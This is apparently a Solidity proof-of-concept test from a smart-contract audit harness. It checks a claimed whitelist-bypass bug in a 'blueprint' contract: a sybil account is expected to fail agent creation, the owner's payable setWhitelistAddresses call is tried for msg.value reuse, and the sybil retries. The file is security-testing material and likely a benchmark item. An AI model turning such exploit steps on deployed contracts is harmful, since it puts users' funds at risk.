// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9106_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address sybil = address(0xBEEF);
        _attacker(sybil);
        vm.deal(address(this), 1 ether);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(sybil, 1);

        // Step 1: Sybil tries before whitelist - should revert
        vm.prank(sybil);
        vm.expectRevert();
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(1)), "proposal", address(0), "url", 1);

        // Step 2: Owner calls setWhitelistAddresses with value (claimed msg.value reuse)
        address[] memory addrs = new address[](2);
        addrs[0] = sybil;
        addrs[1] = address(0xCAFE);
        (bool ok,) = address(blueprint).call{value: 1 wei}(
            abi.encodeWithSignature("setWhitelistAddresses(address[])", addrs)
        );
        assertTrue(ok, "setWhitelistAddresses not payable - msg.value reuse impossible");

        // Step 3: Sybil retries - would succeed if step 2 had worked
        vm.prank(sybil);
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(1)), "proposal", address(0), "url", 1);
    }
}
